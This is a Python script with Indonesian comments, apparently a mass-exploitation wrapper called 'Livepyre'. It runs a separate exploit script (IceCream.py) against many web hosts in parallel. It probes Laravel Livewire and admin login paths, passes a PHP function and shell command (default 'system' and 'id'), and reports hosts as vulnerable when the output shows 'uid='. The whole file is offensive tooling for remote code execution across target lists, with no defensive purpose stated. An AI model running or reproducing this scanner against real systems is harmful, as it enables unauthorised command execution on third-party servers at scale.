#!/usr/bin/env python3

import argparse
import os
import subprocess
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

# Warna MacBook Pro Sultan
GREEN, YELLOW, CYAN, RESET, BOLD = '\033[92m', '\033[93m', '\033[96m', '\033[0m', '\033[1m'

DEFAULT_PATHS = ['', '/login', '/admin', '/admin/login', '/user/login', '/panel/login', '/app/login', '/livewire/livewire.js']

def run_exploit(target_path, function, param):
    """Memanggil script asli lewat subprocess (Mirroring Terminal)"""
    try:
        # Panggil script asli lo kayak lo ngetik di terminal
        # Sesuaikan 'IceCream.py' dengan nama file asli lo
        cmd = [sys.executable, "IceCream.py", "-u", target_path, "-f", function, "-p", param]
        
        # Jalankan dan ambil outputnya
        result = subprocess.run(cmd, capture_output=True, text=True)
        
        output = result.stdout + result.stderr
        
        # Filter: Cuma tampilin kalau ada hasil 'daging'
        if "Payload works" in output or "uid=" in output:
            print(f"\n{GREEN}{BOLD}[!] VULNERABLE FOUND: {target_path}{RESET}")
            # Ambil bagian output payload-nya aja biar bersih
            if "output:" in output:
                payload_out = output.split("output:")[-1].strip()
                print(f"{YELLOW}Output: {payload_out}{RESET}")
            else:
                print(output) # Print semua kalau ga ketemu kata 'output:'
            print(f"{BOLD}{'-'*60}{RESET}")
            return True
    except Exception:
        pass
    return False

def process_host(base_url, args):
    base_url = base_url.rstrip('/')
    
    # Pilih path yang mau dicek
    paths = DEFAULT_PATHS if len(base_url.split('/')) <= 3 else ['']
    
    found = False
    for path in paths:
        if found: break
        target = f"{base_url}{path}"
        
        if not args.list: print(f"{CYAN}[*] Checking: {target}{RESET}")
        
        if run_exploit(target, args.function, args.param):
            found = True
    return found

def main():
    parser = argparse.ArgumentParser(description="Livepyre - Subprocess Mode")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-u", "--url", help="Target URL")
    group.add_argument("-l", "--list", help="Path file list")
    parser.add_argument("-f", "--function", default="system")
    parser.add_argument("-p", "--param", default="id")
    parser.add_argument("-t", "--threads", type=int, default=50)
    
    args = parser.parse_args()

    # Load targets
    raw_targets = [args.url.strip()] if args.url else []
    if args.list and os.path.exists(args.list):
        with open(args.list, 'r') as f:
            raw_targets = [line.strip() for line in f if line.strip()]

    targets = []
    for t in raw_targets:
        u = t.rstrip('/')
        if not u.startswith(('http://', 'https://')): u = 'https://' + u
        targets.append(u)

    print(f"{BOLD}{YELLOW}[*] Memulai Scan pada {len(targets)} Host...{RESET}")

    max_workers = args.threads if args.list else 1

    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = {executor.submit(process_host, target, args): target for target in targets}
        for i, future in enumerate(as_completed(futures), 1):
            if args.list and i % 10 == 0:
                print(f"{YELLOW}[Progress: {i}/{len(targets)}]{RESET}")

    print(f"\n{BOLD}{GREEN}[+] Selesai, Sultan!{RESET}")

if __name__ == "__main__":
    main()
